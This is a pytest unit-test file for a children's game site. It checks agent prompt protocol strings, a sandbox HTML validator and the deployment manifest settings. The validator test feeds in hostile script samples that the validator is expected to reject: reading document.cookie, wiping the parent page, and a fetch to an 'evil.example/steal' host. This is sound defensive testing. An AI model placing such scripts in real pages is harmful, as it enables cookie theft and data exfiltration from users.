"""目标 #713 后端与协议规范单元测试：系统提示词、沙箱 HTML 安全校验、site.json 与 full 打包。"""
from __future__ import annotations

import json
from pathlib import Path

import pytest

from backend.app.director import validate_sandbox_html
from backend.app.tonglu import SITE_AGENT_SYSTEM_PROMPT
from tools.build_site_zip import build_manifest

REPO_ROOT = Path(__file__).resolve().parents[2]


def test_site_json_and_prompts_include_game_finish_protocol_and_restraint():
    site = json.loads((REPO_ROOT / "site.json").read_text("utf-8"))
    # 完整保留 #699 权限声明与 platform_scopes
    assert site["permissions"] == ["microphone", "voice:call", "site_agent:task", "site_agent:control"]
    scopes = [item["scope"] for item in site["platform_scopes"]]
    assert scopes == ["profile:read", "tasks:read", "voice:tts", "voice:asr"]

    for prompt in (
        site["agent"]["system_prompt"],
        site["site_agent"]["system_prompt"],
        SITE_AGENT_SYSTEM_PROMPT,
    ):
        assert "kids-island:game_finished" in prompt
        assert "kids-island-game" in prompt
        assert "postMessage" in prompt
        assert "window.KidsGame" in prompt
        assert "单步点击" in prompt  # 克制高频推送原则

    arch_doc = (REPO_ROOT / "docs" / "architecture.md").read_text("utf-8")
    assert "kids-island:game_finished" in arch_doc
    assert "kids-island:game_progress" in arch_doc
    assert "kids-island-game" in arch_doc
    assert "4096" in arch_doc


def test_validate_sandbox_html_allows_postmessage_protocol_and_blocks_unsafe():
    bear_game_html = """<!doctype html>
    <html lang="zh-CN">
    <head><meta charset="utf-8"><title>小熊森林数数</title></head>
    <body>
      <h1>小熊森林数数</h1>
      <button id="win">完成</button>
      <script>
        document.getElementById('win').addEventListener('click', function () {
          window.parent.postMessage({
            type: 'kids-island:game_finished',
            protocol: 'kids-island-game',
            version: 1,
            data: { game_name: '小熊森林数数', cleared: true, score: 100, stars: 3 }
          }, '*');
        });
      </script>
    </body>
    </html>"""
    validate_sandbox_html(bear_game_html)

    for bad in (
        "<script>console.log(document.cookie)</script>",
        "<script>window.parent.document.body.innerHTML=''</script>",
        "<script>fetch('https://evil.example/steal')</script>",
        "<script>localStorage.getItem('x')</script>",
    ):
        with pytest.raises(ValueError):
            validate_sandbox_html(bad)


def test_full_mode_manifest_preserves_699_permissions_db_and_updated_prompt():
    manifest = build_manifest(
        image="ghcr.io/acmol/kids-island-backend:deadbeef",
        mode="full",
        tonglu_site_id="c6a10e8f-ff03-465b-94ca-3adf9a3e682a",
    )
    assert manifest["permissions"] == ["microphone", "voice:call", "site_agent:task", "site_agent:control"]
    assert len(manifest["platform_scopes"]) == 4
    assert manifest["backend"]["env"]["KIDS_DB"] == "/data/kids.db"
    assert manifest["backend"]["env"]["KIDS_ALLOW_LOCAL_OWNER"] == "0"
    assert "kids-island:game_finished" in manifest["agent"]["system_prompt"]
    assert "kids-island:game_finished" in manifest["site_agent"]["system_prompt"]


def test_sw_caches_game_finish_bridge():
    sw = (REPO_ROOT / "frontend" / "sw.js").read_text("utf-8")
    assert "/js/game-finish-bridge.js" in sw
